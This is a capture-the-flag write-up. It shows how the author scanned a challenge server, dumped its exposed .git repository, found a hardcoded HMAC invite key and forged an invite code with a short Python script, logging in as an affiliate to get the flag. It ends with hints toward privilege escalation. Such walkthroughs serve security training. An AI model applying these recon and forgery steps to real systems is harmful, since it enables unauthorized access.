# Challenge Name: Forge Me an Invite

![Date](https://img.shields.io/badge/Date-26.12.2026-brightgreen.svg)  
![Value](https://img.shields.io/badge/Value-150-blue.svg)  

## Description 

Our lead from the previous challenge [Peek-a-Boo, I See Your Origin](https://github.com/BaadMaro/CTF/blob/main/PwnArena%20Operation%20Wrecking%20Ball/Peek-a-Boo%2C%20I%20See%20Your%20Origin/README.md)

```
origin=162.243.72.135 svc=messaging
```

## Detailed solution 

I started by scanning the IP address `162.243.72.135` using `naabu`

```
naabu -host 162.243.72.135 -p - 
```
```
162.243.72.135:50505
162.243.72.135:22
```

We have two open ports: 22 (SSH) and 50505 (HTTP)

Let's check the web app at http://162.243.72.135:50505/

<img width="1280" height="699" alt="image" src="https://github.com/user-attachments/assets/1352d717-db96-49b3-8f9c-16c2b5d2dabc" />

I did a quick content discovery check. I was able to identify the existence of the `/.git/` directory and that the files inside it are accessible.

I used [git-dumper](https://github.com/arthaud/git-dumper) to dump the whole Git repository 

```
git-dumper http://162.243.72.135:50505/ git
```
```
[-] Testing http://162.243.72.135:50505/.git/HEAD [200]
[-] Testing http://162.243.72.135:50505/.git/ [403]
[-] Fetching common files
[-] Fetching http://162.243.72.135:50505/.gitignore [404]
[-] http://162.243.72.135:50505/.gitignore responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/description [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/post-receive.sample [404]
[-] http://162.243.72.135:50505/.git/hooks/post-receive.sample responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/COMMIT_EDITMSG [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/applypatch-msg.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/pre-applypatch.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/post-commit.sample [404]
[-] Fetching http://162.243.72.135:50505/.git/hooks/pre-push.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/update.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/post-update.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/commit-msg.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/info/exclude [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/pre-rebase.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/pre-commit.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/hooks/pre-receive.sample [200]
[-] http://162.243.72.135:50505/.git/hooks/post-commit.sample responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/objects/info/packs [404]
[-] http://162.243.72.135:50505/.git/objects/info/packs responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/hooks/prepare-commit-msg.sample [200]
[-] Fetching http://162.243.72.135:50505/.git/index [200]
[-] Finding refs/
[-] Fetching http://162.243.72.135:50505/.git/FETCH_HEAD [404]
[-] http://162.243.72.135:50505/.git/FETCH_HEAD responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/HEAD [200]
[-] Fetching http://162.243.72.135:50505/.git/info/refs [404]
[-] http://162.243.72.135:50505/.git/info/refs responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/HEAD [200]
[-] Fetching http://162.243.72.135:50505/.git/ORIG_HEAD [404]
[-] http://162.243.72.135:50505/.git/ORIG_HEAD responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/heads/staging [404]
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/heads/main [404]
[-] http://162.243.72.135:50505/.git/logs/refs/heads/main responded with status code 404
[-] http://162.243.72.135:50505/.git/logs/refs/heads/staging responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/config [200]
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/remotes/origin/main [404]
[-] http://162.243.72.135:50505/.git/logs/refs/remotes/origin/main responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/heads/development [404]
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/remotes/origin/HEAD [404]
[-] http://162.243.72.135:50505/.git/logs/refs/heads/development responded with status code 404
[-] http://162.243.72.135:50505/.git/logs/refs/remotes/origin/HEAD responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/heads/master [200]
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/remotes/origin/development [404]
[-] http://162.243.72.135:50505/.git/logs/refs/remotes/origin/development responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/remotes/origin/staging [404]
[-] http://162.243.72.135:50505/.git/logs/refs/remotes/origin/staging responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/remotes/origin/production [404]
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/stash [404]
[-] http://162.243.72.135:50505/.git/logs/refs/remotes/origin/production responded with status code 404
[-] http://162.243.72.135:50505/.git/logs/refs/stash responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/heads/main [404]
[-] http://162.243.72.135:50505/.git/refs/heads/main responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/packed-refs [404]
[-] http://162.243.72.135:50505/.git/packed-refs responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/remotes/origin/HEAD [404]
[-] http://162.243.72.135:50505/.git/refs/remotes/origin/HEAD responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/heads/master [200]
[-] Fetching http://162.243.72.135:50505/.git/refs/remotes/origin/master [404]
[-] http://162.243.72.135:50505/.git/refs/remotes/origin/master responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/heads/development [404]
[-] http://162.243.72.135:50505/.git/refs/heads/development responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/heads/staging [404]
[-] http://162.243.72.135:50505/.git/refs/heads/staging responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/remotes/origin/main [404]
[-] http://162.243.72.135:50505/.git/refs/remotes/origin/main responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/remotes/origin/staging [404]
[-] http://162.243.72.135:50505/.git/refs/remotes/origin/staging responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/remotes/origin/master [404]
[-] Fetching http://162.243.72.135:50505/.git/logs/refs/heads/production [404]
[-] http://162.243.72.135:50505/.git/logs/refs/heads/production responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/main [404]
[-] http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/main responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/staging [404]
[-] http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/staging responded with status code 404
[-] http://162.243.72.135:50505/.git/logs/refs/remotes/origin/master responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/main [404]
[-] http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/main responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/stash [404]
[-] http://162.243.72.135:50505/.git/refs/stash responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/production [404]
[-] Fetching http://162.243.72.135:50505/.git/refs/remotes/origin/development [404]
[-] http://162.243.72.135:50505/.git/refs/remotes/origin/development responded with status code 404
[-] http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/production responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/heads/production [404]
[-] http://162.243.72.135:50505/.git/refs/heads/production responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/master [404]
[-] http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/master responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/development [404]
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/master [404]
[-] http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/master responded with status code 404
[-] http://162.243.72.135:50505/.git/refs/wip/wtree/refs/heads/development responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/staging [404]
[-] http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/staging responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/production [404]
[-] http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/production responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/development [404]
[-] http://162.243.72.135:50505/.git/refs/wip/index/refs/heads/development responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/refs/remotes/origin/production [404]
[-] http://162.243.72.135:50505/.git/refs/remotes/origin/production responded with status code 404
[-] Finding packs
[-] Finding objects
[-] Fetching objects
[-] Fetching http://162.243.72.135:50505/.git/objects/5e/8cbc0d1aad2f4a806070eb1cacadc4aad74f03 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/03/cfe6e0ae931b01d70ce572c57a14a84a3d4106 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/bd/b61ec2417a8aa3e649d39c8ceeebd4bc552a9f [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/f4/b1f09c479156461f4aa5b481a88ba8843af46f [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/9d/da6dbc0516c9ecbc81045abbacf4d64a568ea1 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/46/65f650bdf372ac5b3cca0df5aa30d59402ddf7 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/f9/112517f9e4a1526aa0da4b49f8198b81580285 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/5a/a06792b8a81caabf8774a188b7e1d622dcb424 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/56/f0b82cf033dbe66ec46bfefc68e53bb844ff63 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/2c/82d25e1ef44d6f4f1cd7bf3bf485bd840505b1 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/8f/a1691c8189cbfbfc92cd72d445391afe4524e0 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/c1/1cda4925afaa951f07636f82315b25a0fa72fa [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/00/00000000000000000000000000000000000000 [404]
[-] http://162.243.72.135:50505/.git/objects/00/00000000000000000000000000000000000000 responded with status code 404
[-] Fetching http://162.243.72.135:50505/.git/objects/14/8e64aeca3f6f7566aa409309df62f5da6a7e49 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/cb/229bd3de00f632cf131868f30cece439b63f86 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/9a/625ff743b308bea03aa4d3bfb77d85b5c83e2d [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/80/b9e4b35865438c12c78ba7ae9785534bf53df6 [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/78/b880fc68f238ad64a7459d2faf6a681b75ce3c [200]
[-] Fetching http://162.243.72.135:50505/.git/objects/b4/a117305fe0addeb2ee702051df9b508f4f3c23 [200]
[-] Running git checkout .
```

Here are the files [git.zip](https://github.com/BaadMaro/CTF/blob/main/PwnArena%20Operation%20Wrecking%20Ball/Forge%20Me%20an%20Invite/git.zip)

```
├── .gitignore
├── app.py
├── app.py
├── requirements.txt
├── signing.py
├── static
│   ├── avatars
│   │   └── whiterose.png
│   ├── ghost.svg
│   └── style.css
└── templates
    ├── _av.html
    ├── base.html
    ├── builds.html
    ├── dashboard.html
    ├── login.html
    └── thread.html
```

In `app.py`, I was able to find the invite feature code

```py
# Affiliate self-enrollment requires a partner invite. An invite is an HMAC tag
# we mint out-of-band for vouched addresses, bound to the affiliate's own email.
# INVITE_KEY is a build-time constant baked into the release; the operational
# session secret is a separate value injected from the environment at deploy.
INVITE_KEY = b"gh0st-affil-invites-2026Q4"

def mint_invite(email):
    tag = hmac.new(INVITE_KEY, ("affiliate|" + email).encode(),
                   hashlib.sha256).hexdigest()[:20]
    return "GA-" + tag
```

So all we need to do is choose an email and generate a custom invite that starts with GA- to use on the web page.

Here is a simple Python script for it

```py
import hmac
import hashlib

INVITE_KEY = b"gh0st-affil-invites-2026Q4"

def mint_invite(email):
    tag = hmac.new(INVITE_KEY, ("affiliate|" + email).encode(),
                   hashlib.sha256).hexdigest()[:20]
    return "GA-" + tag

email = "baadmaro@pwn.ctf"
print(email)
print(mint_invite(email))
```

```
baadmaro@pwn.ctf
GA-dadb285aded6bea2522a
```

<img width="337" height="267" alt="image" src="https://github.com/user-attachments/assets/60cd385d-1acc-45e0-b4db-1e31abeaef97" />

After using the email and its invite code to enroll, I got a valid session

```http
POST /enroll HTTP/1.1
Host: 162.243.72.135:50505
Content-Length: 55
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36
Origin: http://162.243.72.135:50505
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/jxl,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://162.243.72.135:50505/enroll
Accept-Encoding: gzip, deflate, br
Accept-Language: en-US,en;q=0.9
Connection: keep-alive

email=baadmaro%40pwn.ctf&invite=GA-dadb285aded6bea2522a
```

```http
HTTP/1.1 302 FOUND
Server: nginx/1.26.3
Date: Sat, 26 Dec 2026 04:45:39 GMT
Content-Type: text/html; charset=utf-8
Content-Length: 207
Connection: keep-alive
Location: /dashboard
Set-Cookie: gm_session=dWlkPTk4Jm5hbWU9YmFhZG1hcm8mdGllcj1hZmZpbGlhdGU=.e877a79f4b1a4ccacb257581c16f54130b8079852b549da69e747f6fe1ec243d; Path=/

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/dashboard">/dashboard</a>. If not, click the link.

```

<img width="2559" height="1528" alt="image" src="https://github.com/user-attachments/assets/c7b62852-5d10-4b41-b216-3e927d862f5e" />

As we can see, we were able to get a session with the affiliate role and obtain the flag

## Flag

```
pwn{143dbfe536d2913a05c803c9e385aef0}
```

## Lead for next challenge

- The App http://162.243.72.135:50505/ and source code [git.zip](https://github.com/BaadMaro/CTF/blob/main/PwnArena%20Operation%20Wrecking%20Ball/Forge%20Me%20an%20Invite/git.zip)
- Trying to escalate our role to other tiers 

```
TIER_RANK = {"affiliate": 1, "operator": 2, "admin": 3}
```
- A display name change feature in the dashboard

```py
@app.post("/profile")
def profile():
    sess = current()
    if not sess:
        abort(401)
    name = request.form.get("display_name", "")
    con = db()
    con.execute("UPDATE users SET name=? WHERE uid=?", (name, sess["uid"]))
    con.commit()
    con.close()
    # refresh the session so the UI reflects the new display name
    resp = make_response(redirect("/dashboard"))
    resp.set_cookie("gm_session", signing.issue(sess["uid"], name, sess["tier"]))
    return resp
```
